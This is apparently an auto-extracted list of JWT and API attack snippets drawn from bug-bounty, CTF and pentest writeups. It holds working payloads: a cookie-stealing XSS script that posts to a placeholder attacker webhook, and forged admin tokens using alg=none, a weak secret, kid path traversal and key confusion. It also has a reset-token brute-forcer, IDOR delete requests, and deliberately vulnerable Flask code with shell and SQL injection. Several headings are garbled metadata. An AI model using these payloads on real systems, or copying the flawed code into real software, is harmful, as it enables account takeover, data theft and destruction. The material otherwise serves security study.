# Payloads — jwt

_Verbatim payload / request patterns extracted from findings in this repo. Nothing invented._

## 1. IDOR in TalentMAP API can be abused to enumerate personal information of all the users
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/v1/permission/user/{USER_ID}/ HTTP/1.1

Host: localhost:8000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:91.0) Gecko/20100101 Firefox/91.0
Accept: application/json
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: http://localhost:8000/
JWT: {token}
Connection: close
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
```

## 2. 🔍 $39.5M in Exolix Swap History Exposed via Broken API
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s 'https://exolix.com/api/v2/transactions?page=1&size=100' \
  -H 'Authorization: Bearer eyJhbGciOi...REDACTED'
```

## 3. - **Author/Published (RSS):** Dhiren Kumar Pradhan / Fri, 06 Nov 2026 15:02:01 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
@app.get("/api/me")
def me():
    token = request.headers.get("Authorization", "").removeprefix("Bearer ").strip()
    try:
        # Three separate mistakes live on the next line.
        claims = jwt.decode(token, PUBLIC_KEY, algorithms=["RS256", "HS256"])
    except jwt.PyJWTError as e:
        return jsonify(error=str(e)), 401
    return jsonify(claims)
```

## 4. - **Author/Published (RSS):** Dhiren Kumar Pradhan / Fri, 06 Nov 2026 15:02:01 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
@app.get("/api/admin")
def admin():
    token = request.headers.get("Authorization", "").removeprefix("Bearer ").strip()
    claims = jwt.decode(token, PUBLIC_KEY, algorithms=["RS256", "HS256"])
    if claims.get("role") != "admin":
        return jsonify(error="forbidden"), 403
    return jsonify(secret="the crown jewels")
```

## 5. IDOR via Weak JWT Validation Leading to Unauthorized Data Access
- Source: `telegram writeups (verbatim excerpts)`

```
GET /user-profile/profile
Authorization: Bearer <JWT>
```

## 6. Real Estate CRM Pentest
- Source: `telegram writeups (verbatim excerpts)`

```
# No Authorization header — completely unauthenticated
curl -X GET "https://[REDACTED].supabase.co/rest/v1/users?select=*" \
  -H "apikey: [PUBLIC_ANON_KEY]"
```

## 7. Real Estate CRM Pentest
- Source: `telegram writeups (verbatim excerpts)`

```
curl -X DELETE \
  "https://[REDACTED].supabase.co/rest/v1/records?id=eq.[VICTIM-UUID-REDACTED]" \
  -H "Authorization: Bearer [OWN-TOKEN-REDACTED]" \
  -H "apikey: [REDACTED]"
```

## 8. Real Estate CRM Pentest
- Source: `telegram writeups (verbatim excerpts)`

```
curl "https://[REDACTED].supabase.co/rest/v1/records?id=eq.[VICTIM-UUID-REDACTED]" \
  -H "Authorization: Bearer [OWN-TOKEN-REDACTED]"
# Returns: []  ← record deleted, exploitation confirmed
```

## 9. Real Estate CRM Pentest
- Source: `telegram writeups (verbatim excerpts)`

```
<script>
  fetch('https://[ATTACKER-WEBHOOK-REDACTED]/?c=' + document.cookie)
</script>
```

## 10. Real Estate CRM Pentest
- Source: `telegram writeups (verbatim excerpts)`

```
[Step 1 — F-01: Unauthenticated API Access]
  └─► GET /rest/v1/users?select=*  (no auth required)
  └─► Result: All admin UUIDs, emails, roles extracted
```

## 11. ​Broken Authentication ability to ATO via JWT Algorithm Manipulation
- Source: `telegram writeups (verbatim excerpts)`

```
header: "alg": "HS256" menjadi "alg": "none".
Ubah payload: "role": "user" menjadi "role": "admin".
Hapus bagian signature (karakter setelah titik kedua), tapi sisakan titiknya. Format: header.payload.
```

## 12. - **Author/Published (RSS):** Tyrion404 / Tue, 01 Sep 2026 20:58:58 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "openapi": "3.1.0",
  "info": {"title": "Spend Alice API", "version": "0.1.0"},
  "paths": {
    "/userBasedssoAuthentication": {"post": {...}},
    "/getAliceRequestAccess": {"post": {...}},
    "/getAliceAccessibleDatatsets": {"post": {...}},
    "/getAliceStoreMsgV2Base64": {"post": {...}},
    "/getAliceChatLogsV2": {"post": {...}},
    "/getAliceWithinChatFeedback": {"post": {...}},
    "/streamAliceCDOResponse": {"post": {...}},
    "/generateCDOToken": {"get": {...}},
    "/": {"get": {...}}
  }
}
```

## 13. - **Author/Published (RSS):** Tyrion404 / Tue, 01 Sep 2026 20:58:58 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "event": "tool_response",
  "message": {
    "content": {
      "result": "Never use quotes around column names or table names. Only use quotes to create column name aliases. Always round metric values to 2 decimal places. Always order by descending for the metric used in the result unless date columns are present. Always use ILIKE '%example%' for filter conditions. Always order by ascending for STATUS_CODE, and then by descending for TOTAL_CONTRACT_VALUE. Always select all columns used in the filter or WHERE clause."
    }
  }
}
```

## 14. OpenAI Codex Security CLI Guide: 14 Bugs, Full Playbook
- Source: `telegram writeups (verbatim excerpts)`

```
### Scan Summary
| Field | Value |
| --- | --- |
| Reportable DSS findings | 14 |
| Report severity mix | critical: 1, high: 10, medium: 3 |
| Report confidence mix | high: 14 |
| Coverage | partial |
## Threat Model
Flask API accepts unauthenticated HTTP input that reaches database,
filesystem, subprocess, YAML, template, and JWT boundaries.
### Assets
- credentials
- tokens
- orders
- filesystem
- server execution
### Trust Boundaries
- HTTP request to Flask route
- route to SQLite/filesystem/subprocess/parser
### Attacker Capabilities
- send HTTP requests
- upload files
- control query, path, header, and JSON values
```

## 15. OpenAI Codex Security CLI Guide: 14 Bugs, Full Playbook
- Source: `telegram writeups (verbatim excerpts)`

```
@api.route("/admin/run")
def admin_run():
    cmd = request.args.get("cmd", "id")
    out = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
    return out
```

## 16. OpenAI Codex Security CLI Guide: 14 Bugs, Full Playbook
- Source: `telegram writeups (verbatim excerpts)`

```
# login
conn.execute(
    f"SELECT id, username, role FROM users WHERE username = '{username}' AND password = '{password}'"
)
# orders
conn.execute(f"SELECT ... FROM orders WHERE id = {order_id}")
conn.execute(f"SELECT ... FROM orders WHERE notes LIKE '%{q}%'")
```

## 17. OpenAI Codex Security CLI Guide: 14 Bugs, Full Playbook
- Source: `telegram writeups (verbatim excerpts)`

```
mkdir -p /tmp/codex-exports-shop
chmod 700 /tmp/codex-exports-shop
cd /tmp/shop-api-lab
npx @openai/codex-security export /tmp/codex-security-results-shop \
  --export-format sarif \
  --output /tmp/codex-exports-shop/findings.sarif \
  --source-root /tmp/shop-api-lab
```

## 18. OpenAI Codex Security CLI Guide: 14 Bugs, Full Playbook
- Source: `telegram writeups (verbatim excerpts)`

```
set -euo pipefail
# CI: put the OpenAI API key in the job secret store, then:
export OPENAI_API_KEY="${OPENAI_API_KEY:?missing OPENAI_API_KEY}"
REPOSITORY="$PWD"
SCAN_DIR="$(mktemp -d /tmp/codex-security-results.XXXXXX)"
EXPORT_DIR="$(mktemp -d /tmp/codex-exports.XXXXXX)"
chmod 700 "$SCAN_DIR" "$EXPORT_DIR"
npx @openai/codex-security@latest scan "$REPOSITORY" \
  --diff origin/main \
  --head HEAD \
  --auth api-key \
  --model gpt-5.6-terra \
  --effort medium \
  --max-cost 5 \
  --output-dir "$SCAN_DIR" \
  --fail-on-severity high \
  --json
npx @openai/codex-security export "$SCAN_DIR" \
  --export-format sarif \
  --output "$EXPORT_DIR/findings.sarif" \
  --source-root "$REPOSITORY"
```

## 19. admin.8x8.vc
- Source: `telegram writeups (verbatim excerpts)`

```
GET /meet-external/spot-roomkeeper/v1/calendar/auth/init?successRedirectUrl=https%3A%2F%2Fadmin.8x8.vc%2F%23%2Frooms%2Fadd HTTP/2
Host: admin.8x8.vc
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:97.0) Gecko/20100101 Firefox/97.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
Referer: https://admin.8x8.vc/
Content-Type: application/json
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Te: trailers
Connection: close
Authorization: <Member user's JWT>
```

## 20. Double forward slash breaks server-side restrictions & allows access to prohibited services from a partner account
- Source: `telegram writeups (verbatim excerpts)`

```
POST //api/v2/autorebates/groups/ HTTP/2
Host: my.exnesstrade.pro
Content-Type: application/json
Authorization: JWT xyz

{
"group_title":"Test"
}
```

## 21. Exploiting All 10 OWASP API Security Risks in vAPI (+ Bonus Arena Challenges)
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "message": "Hey! I didn't log and monitor all the requests you've been sending. That's on me...",
  "flag": "flag{api10_5db611f7c1ffd747971f}"
}
```

## 22. aries mobile agent react native
- Source: `telegram writeups (verbatim excerpts)`

```
/bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"
```

## 23. Member-only story
- Source: `telegram writeups (verbatim excerpts)`

```
POST /api/verify-otp HTTP/1.1  
Host: redacted.com  
Authorization: Bearer…
```

## 24. [JWT \[JSON WEB TOKENS\] \[ ALGORITHM CONFUSION ATTACK\] (0x03)](https://medium.com/bugbountywriteup/jwt-json-web-tokens-explanation-exploitation-0x02-cea23008314f?source=user_profile---------0---------------------------
- Source: `telegram writeups (verbatim excerpts)`

```
import jwt
public_key = "-----BEGIN PUBLIC KEY-----\n<public-key-of-server>\n-----END PUBLIC KEY-----\n"
token = request.cookies.get("session")
# The following generic verify() method assumes an algorithm-agnostic approach
def verify(token, secretOrPublicKey):
    decoded_token = jwt.decode(token, secretOrPublicKey, algorithms=["RS256", "HS256"])===> HERE LIES THE PROBLEM
    return decoded_token
verified_token = verify(token, public_key)
```

## 25. Overview
- Source: `telegram writeups (verbatim excerpts)`

```
GET /redacted/reset?secret=123456 HTTP/2
HOST: redacted.com
```

## 26. Overview
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
url = "redacted"
endpoint = "/redacted/reset/"
for i in range(1000000):
    secret = str(i).zfill(6)
    url = f"https://{url}/{endpoint}?token={secret}"
    response = requests.get(url)
    if "eyJ" in response.text:
        print(f"Valid token found: {secret}")
        print(response.text)
        break
```

## 27. When Pre-Account Takeover Actually Means Pre-Account Takeover
- Source: `telegram writeups (verbatim excerpts)`

```
POST /org/current/org/{id}/users
Host: api.target.com
Authorization: Bearer <owner JWT>
{
  "email": "email_we_dont_own@target.com",
  "role": "ROLE_WHATEVER",
  "permission_to_refund": true,
  "privileges": []
}
```

## 28. 3 Step IDOR in HackerResume
- Source: `telegram writeups (verbatim excerpts)`

```
PUT /ats/tasks/283 HTTP/1.1
Host: hackerresume.com
Authorization: Bearer JWT
{"company_name":"Facebook","job_title":"Data Scientist","resume_link":"ufivie","notes":"evievievk bso3o","salary":"","contact_name":"","contact_email":"","linkedin":"","board_id":"1926","stage_id":"70666"}
```

## 29. 3 Step IDOR in HackerResume
- Source: `telegram writeups (verbatim excerpts)`

```
POST /ats/stages HTTP/1.1
Host: hackerresume.com
Authorization: Bearer JWT
{"name":"hacked","board_id":"1026","user_id":"RUbkHekbYC26vGlSf7L","user_email":"test@test.com"}
```

## 30. JWT Security TryHackMe Room Walkthrough
- Source: `telegram writeups (verbatim excerpts)`

```
payload = {
    "username": username,
    "password": password,
    "admin": 0,
    "flag": "[redacted]"
}
access_token = jwt.encode(payload, self.secret, algorithm="HS256")
```

## 31. JWT Security TryHackMe Room Walkthrough
- Source: `telegram writeups (verbatim excerpts)`

```
payload = {
    "username": "admin",
    "admin": 1
}
```

## 32. Introduction to JWT
- Source: `telegram writeups (verbatim excerpts)`

```
#Header
{
  "alg": "HS256",
  "typ": "JWT"
}
#Payload
{
  "username": "admin"
}
```

## 33. Introduction to JWT
- Source: `telegram writeups (verbatim excerpts)`

```
#Header
{
  "alg": "none",
  "typ": "JWT"
}
#Payload
{
  "username": "admin"
}
```

## 34. TryHackMe Hammer
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "alg": "HS256",
  "kid": "/var/www/html/188ade1.key",
  "typ": "JWT"
}
{
  "iss": "http://hammer.thm",
  "aud": "http://hammer.thm",
  "iat": 1725193591,
  "exp": 1725199591,
  "data": {
    "user_id": 1,
    "email": "tester@hammer.thm",
    "role": "admin"
  }
}
HMACSHA256(
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  
)
```

## 35. TryHackMe Hammer
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "alg": "HS256",
  "kid": "/var/www/html/188ade1.key",
  "typ": "JWT"
}
{
  "iss": "http://hammer.thm",
  "aud": "http://hammer.thm",
  "iat": 1725193591,
  "exp": 1725199591,
  "data": {
    "user_id": 1,
    "email": "tester@hammer.thm",
    "role": "admin"
  }
}
HMACSHA256(
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  
)
```

## 36. How I Found an Unauthenticated Azure Function API Exposing 197 Employee PII Records
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s -w "\nHTTP: %{http_code}\n" \
  https://[redacted]/api/navuser
# HTTP: 401
```

## 37. How I Found an Unauthenticated Azure Function API Exposing 197 Employee PII Records
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s -w "\nHTTP: %{http_code}\n" \
  https://[redacted]/api/navuser
# HTTP: 401
```

## 38. Correlating SAST, DAST & SCA with Production Risk in CI/CD (2026 Playbook) - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
# app.py - minimal vulnerable service for testing SAST + SBOM + DAST correlation
import sqlite3
import jwt
from flask import Flask, request, jsonify
app = Flask(__name__)
SECRET = "dev-secret"
@app.route("/api/v1/users")
def get_user():
    uid = request.args.get("id", "1")
    conn = sqlite3.connect(":memory:")
    conn.execute("CREATE TABLE users (id INT, name TEXT)")
    conn.execute("INSERT INTO users VALUES (1, 'alice')")
    # Unsanitized SQL sink (SAST + DAST will confirm)
    rows = conn.execute(f"SELECT id, name FROM users WHERE id = {uid}").fetchall()
    return jsonify(rows)
@app.route("/api/v1/auth")
def auth():
    token = jwt.encode({"user": "alice", "role": "user"}, SECRET, algorithm="HS256")
    return jsonify({"token": token.decode() if isinstance(token, bytes) else token})
```

## 39. Correlating SAST, DAST & SCA with Production Risk in CI/CD (2026 Playbook) - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
name: Correlated AppSec Gate
on:
  pull_request:
    branches: [ main ]
permissions:
  contents: read
  security-events: write
jobs:
  appsec-correlate:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - name: Run Semgrep (SAST -> SARIF)
        run: |
          pip install semgrep
          semgrep scan --config auto --sarif --output semgrep.sarif .
      - name: Upload Semgrep SARIF
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: semgrep.sarif
          category: semgrep
      - name: Generate CycloneDX SBOM & Scan (Trivy)
        uses: aquasecurity/trivy-action@0.28.0
        with:
          scan-type: 'fs'
          format: 'cyclonedx'
          output: 'sbom.cdx.json'
      - name: Scan SBOM for CVEs (Trivy SCA)
        uses: aquasecurity/trivy-action@0.28.0
        with:
          scan-type: 'sbom'
          input: 'sbom.cdx.json'
          format: 'json'
          output: 'trivy-sca.json'
      - name: Run Nuclei (DAST against staging preview)
        run: |
          nuclei -u "${{ secrets.STAGING_PREVIEW_URL }}" \
            -severity critical,high,medium \
            -rl 25 -jsonl -o nuclei-dast.jsonl
      - name: Correlate & Enforce P0 Gate
        run: |
          python3 correlate_sarif.py > correlated-risk.json
          cat correlated-risk.json
          if grep -q '"CRITICAL (P0' correlated-risk.json; then
            echo "Blocking merge: runtime-exploitable P0 vulnerability confirmed."
            exit 1
          fi
```

## 40. Exploiting & Auditing JWTs in 2026: Practical Lab, cURL, Burp & Defense Playbook - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
import base64
import hashlib
import hmac
import json
import os
from flask import Flask, jsonify, request
import jwt
app = Flask(__name__)
HMAC_SECRET = "supersecret"
with open("private.pem", "r") as f:
    RSA_PRIV = f.read()
with open("public.pem", "r") as f:
    RSA_PUB = f.read()
def verify_hs256_raw(token: str, key_bytes: bytes) -> dict:
    p0, p1, p2 = token.split(".")
    expected = base64.urlsafe_b64encode(
        hmac.new(key_bytes, f"{p0}.{p1}".encode(), hashlib.sha256).digest()
    ).rstrip(b"=").decode()
    if not hmac.compare_digest(expected, p2):
        raise ValueError("Invalid signature")
    pad = p1 + "=" * (-len(p1) % 4)
    return json.loads(base64.urlsafe_b64decode(pad))
@app.route("/login", methods=["POST"])
def login():
    user = (request.json or {}).get("username", "alice")
    token = jwt.encode(
        {"sub": "1042", "username": user, "role": "user"},
        HMAC_SECRET,
        algorithm="HS256",
    )
    return jsonify({"token": token})
@app.route("/login-rs256", methods=["POST"])
def login_rs256():
    user = (request.json or {}).get("username", "alice")
    token = jwt.encode(
        {"sub": "1042", "username": user, "role": "user"},
        RSA_PRIV,
        algorithm="RS256",
        headers={"kid": "public.pem"},
    )
    return jsonify({"token": token, "public_key": RSA_PUB})
@app.route("/admin/alg-none")
def admin_alg_none():
    token = request.headers.get("Authorization", "").replace("Bearer ", "")
    hdr = jwt.get_unverified_header(token)
    if hdr.get("alg", "").lower() == "none":
        claims = jwt.decode(token, options={"verify_signature": False})
    else:
        claims = jwt.decode(token, HMAC_SECRET, algorithms=["HS256"])
    if claims.get("role") != "admin":
        return jsonify({"error": "forbidden"}), 403
    return jsonify({"status": "pwned via alg=none", "claims": claims})
@app.route("/admin/hmac")
def admin_hmac():
    token = request.headers.get("Authorization", "").replace("Bearer ", "")
    claims = jwt.decode(token, HMAC_SECRET, algorithms=["HS256"])
    if claims.get("role") != "admin":
        return jsonify({"error": "forbidden"}), 403
    return jsonify({"status": "pwned via weak HMAC secret", "claims": claims})
@app.route("/admin/kid")
def admin_kid():
    token = request.headers.get("Authorization", "").replace("Bearer ", "")
    hdr = jwt.get_unverified_header(token)
    kid = hdr.get("kid", "public.pem")
    # Vulnerable: unsanitized file path from JWT header
    key_bytes = open(os.path.join(".", kid), "rb").read()
    claims = verify_hs256_raw(token, key_bytes)
    if claims.get("role") != "admin":
        return jsonify({"error": "forbidden"}), 403
    return jsonify({"status": "pwned via kid path traversal", "claims": claims})
@app.route("/admin/key-confusion")
def admin_key_confusion():
    token = request.headers.get("Authorization", "").replace("Bearer ", "")
    hdr = jwt.get_unverified_header(token)
    alg = hdr.get("alg", "RS256")
    # Vulnerable: trusts header alg and uses RSA public key for HS256
    if alg == "HS256":
        claims = verify_hs256_raw(token, RSA_PUB.encode())
    else:
        claims = jwt.decode(token, RSA_PUB, algorithms=["RS256"])
    if claims.get("role") != "admin":
        return jsonify({"error": "forbidden"}), 403
    return jsonify({"status": "pwned via RS256->HS256 key confusion", "claims": claims})
if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5055, debug=False)
```

## 41. Exploiting & Auditing JWTs in 2026: Practical Lab, cURL, Burp & Defense Playbook - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
NONE_TOKEN=$(python3 -c '
import base64, json
def b64u(d):
    return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).rstrip(b"=").decode()
print(b64u({"alg": "none", "typ": "JWT"}) + "." + b64u({"sub": "1042", "username": "alice", "role": "admin"}) + ".")
')
curl -s http://127.0.0.1:5055/admin/alg-none \
  -H "Authorization: Bearer $NONE_TOKEN"
```

## 42. Exploiting & Auditing JWTs in 2026: Practical Lab, cURL, Burp & Defense Playbook - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
ADMIN_TOKEN=$(python3 -c '
import jwt
print(jwt.encode({"sub": "1042", "username": "alice", "role": "admin"}, "supersecret", algorithm="HS256"))
')
curl -s http://127.0.0.1:5055/admin/hmac \
  -H "Authorization: Bearer $ADMIN_TOKEN"
```

## 43. Exploiting & Auditing JWTs in 2026: Practical Lab, cURL, Burp & Defense Playbook - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
KID_TOKEN=$(python3 -c '
import jwt
print(jwt.encode(
    {"sub": "1042", "username": "alice", "role": "admin"},
    "",
    algorithm="HS256",
    headers={"kid": "../../../../../../../../dev/null"}
))
')
curl -s http://127.0.0.1:5055/admin/kid \
  -H "Authorization: Bearer $KID_TOKEN"
```

## 44. Exploiting & Auditing JWTs in 2026: Practical Lab, cURL, Burp & Defense Playbook - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
CONFUSED_TOKEN=$(python3 -c '
import base64, hashlib, hmac, json
def b64u(data):
    if isinstance(data, dict):
        data = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()
with open("public.pem", "rb") as f:
    pub_bytes = f.read()
body = b64u({"alg": "HS256", "typ": "JWT"}) + "." + b64u({"sub": "1042", "username": "alice", "role": "admin"})
sig = hmac.new(pub_bytes, body.encode(), hashlib.sha256).digest()
print(body + "." + b64u(sig))
')
curl -s http://127.0.0.1:5055/admin/key-confusion \
  -H "Authorization: Bearer $CONFUSED_TOKEN"
```

## 45. Exploiting & Auditing JWTs in 2026: Practical Lab, cURL, Burp & Defense Playbook - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
import os
import jwt
from flask import abort, request
ALLOWED_ALGORITHMS = ["RS256"]
EXPECTED_ISSUER = "https://auth.example.com"
EXPECTED_AUDIENCE = "api.example.com"
# Pin keys in memory or map kid through a strict static allowlist
KEY_RING = {
    "prod-rsa-2026-01": os.environ["JWT_PUBLIC_KEY_PEM"],
}
def verify_bearer_token() -> dict:
    auth_header = request.headers.get("Authorization", "")
    if not auth_header.startswith("Bearer "):
        abort(401)
    token = auth_header[7:].strip()
    try:
        header = jwt.get_unverified_header(token)
        if header.get("alg") not in ALLOWED_ALGORITHMS:
            abort(401)
        kid = header.get("kid")
        if kid not in KEY_RING:
            abort(401)
        # Reject remote key-fetching headers outright
        if any(k in header for k in ("jku", "x5u", "jwk")):
            abort(401)
        claims = jwt.decode(
            token,
            KEY_RING[kid],
            algorithms=ALLOWED_ALGORITHMS,
            issuer=EXPECTED_ISSUER,
            audience=EXPECTED_AUDIENCE,
            options={"require": ["exp", "iat", "sub"]},
        )
        return claims
    except jwt.PyJWTError:
        abort(401)
```

## 46. IDOR Vulnerability Allowed the Deletion of Any User from an Administrator Account.
- Source: `telegram writeups (verbatim excerpts)`

```
POST /deletePerson HTTP/2
Host: example.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
Accept: application/json
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://example.com/
Authorization: Bearer <jwt>
Content-Type: application/json
Content-Length: 51
Origin: https://example.com
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: corsSec-Fetch-Site: same-site
Te: trailers
```

## 47. IDOR Vulnerability Allowed the Deletion of Any User from an Administrator Account.
- Source: `telegram writeups (verbatim excerpts)`

```
POST /deletePerson HTTP/2
Host: redacted.com
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0
Accept: application/json
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: https://redacted.com/
Authorization: Bearer <jwt>
Content-Type: application/json
Content-Length: 51
Origin: https://redacted.com
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: corsSec-Fetch-Site: same-site
Te: trailers
```

## 48. Exposing PII and SSNs through Persistent Session Tokens — $15,000 Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
GET /apply/information/test.step.php HTTP/2
Host: example.com
Cookie: redactedSession=50e3ab903b3a050035d1b2d74c4bbd711278
```

## 49. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s "https://[REDACTED]-wfapi.[REDACTED].com/swagger/v2/swagger.json" \
  -o /dev/null \
  -w "HTTP: %{http_code}  Size: %{size_download} bytes\n"
```

## 50. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s "https://[REDACTED]-wfapi.[REDACTED].com/swagger/v2/swagger.json" | \
  python3 -c "
import json, sys
d = json.load(sys.stdin)
op = d['paths']['/api/v2/User/Token']['post']
for p in op['parameters']:
    print(f'Param: {p[\"name\"]} → location={p[\"in\"]} required={p.get(\"required\",False)}')
print(f'Total endpoints: {len(d[\"paths\"])}')
"
```

## 51. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
Param: UserName  → location=header  required=False
Param: Password  → location=header  required=False
Param: payloadId → location=header  required=False
Total endpoints: 501
```

## 52. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s -X POST "https://[REDACTED]-wfapi.[REDACTED].com/api/v2/User/Token" \
  -H "UserName: [REDACTED-TESTUSER]" \
  -H "Password: [REDACTED-TESTPASS]" \
  -H "Content-Type: application/json" \
  | python3 -m json.tool
```

## 53. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s -X POST "https://[REDACTED]-wfapi.[REDACTED].com/api/v2/User/Token" \
  -H "UserName: [REDACTED-TESTUSER]" \
  -H "Password: [REDACTED-TESTPASS]" \
  -H "Content-Type: application/json" | python3 -c "
import json, sys, base64
data = json.load(sys.stdin)
jwt = data['accessToken']
payload = jwt.split('.')[1]
payload += '=' * (4 - len(payload) % 4)
claims = json.loads(base64.b64decode(payload))
user = json.loads(claims['User'])
print(json.dumps({
    'UserName': user['UserName'],
    'UserId':   user['UserId'],
    'Roles':    user['Roles'],
    'Issuer':   claims['iss'],
    'Expires':  claims['exp']
}, indent=2))
"
```

## 54. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
{
  "UserName": "[REDACTED-TESTUSER]",
  "UserId":   "[REDACTED-ID]",
  "Roles":    ["requestmanageradmin"],
  "Issuer":   "https://[REDACTED].com",
  "Expires":  1774782420
}
```

## 55. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
NULL_TOKEN=$(curl -s -X POST "https://[REDACTED]-wfapi.[REDACTED].com/api/v2/User/Token" \
  -H "UserName: [REDACTED-NULLUSER]" \
  -H "Password: [REDACTED-TESTPASS]" \
  -H "Content-Type: application/json" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['accessToken'])")
```

## 56. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s "https://[REDACTED]-wfapi.[REDACTED].com/api/v2/application/processList" \
  -H "accessToken: $NULL_TOKEN" \
  -H "Accept: application/json" | python3 -m json.tool
```

## 57. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
[
  {"Name": "Request_Manager",                "DisplayName": "Request Manager"},
  {"Name": "Vendor_Onboarding",              "DisplayName": "Vendor Onboarding"},
  {"Name": "Vendor_Manager_Assignment_table","DisplayName": "Vendor Manager Assignment Master"},
  {"Name": "Announcement",                   "DisplayName": "Manage Announcement"}
]
```

## 58. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
TOKEN=$(curl -s -X POST "https://[REDACTED]-wfapi.[REDACTED].com/api/v2/User/Token" \
  -H "UserName: [REDACTED-TESTUSER]" \
  -H "Password: [REDACTED-TESTPASS]" \
  -H "Content-Type: application/json" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['accessToken'])")
curl -s -X POST "https://[REDACTED]-wfapi.[REDACTED].com/api/v2/application/GetWFAPILogs" \
  -H "accesstoken: $TOKEN" \
  -H "Content-Type: application/json" \
  -H "Accept: application/json" \
  -d '{}' \
  -w "\nHTTP: %{http_code}  Size: %{size_download} bytes\n" \
  -o logs_response.json
```

## 59. No Credentials? No Problem. We Trust You.
- Source: `telegram writeups (verbatim excerpts)`

```
curl -s -X POST \
  "https://[REDACTED]-wfapi.[REDACTED].com/api/v2/application/GetBmRecords?processName=Vendor_Onboarding" \
  -H "accessToken: $TOKEN" \
  -H "Accept: application/json" \
  -o raw_bm.json \
  -w "HTTP: %{http_code}\n"
```

## 60. Access Revoked, But the Resources Were Still Accessible
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/widget/{widgetId}/get_widget
Authorization: Bearer <COLLABORATOR_JWT>
```

## 61. Access Revoked, But the Resources Were Still Accessible
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/widget/{widgetId}/get_widget
Authorization: Bearer <SAME_COLLABORATOR_JWT>
```

## 62. Access Revoked, But the Resources Were Still Accessible
- Source: `telegram writeups (verbatim excerpts)`

```
GET /api/models/glb/{modelId}
Authorization: Bearer <SAME_VIEWER_JWT>
```

## 63. CTF Walkthrough
- Source: `telegram writeups (verbatim excerpts)`

```
GET /test/internal/internal/submissions
Header: 
Script_name: /internal
```

## 64. Cross-Instance JWT Trust
- Source: `telegram writeups (verbatim excerpts)`

```
{"fields":["timestamp","rule_name","event_severity","request_uri","client_ip"],
 "timerange":{"start":<now-86400>},"page":{"length":5}}
```
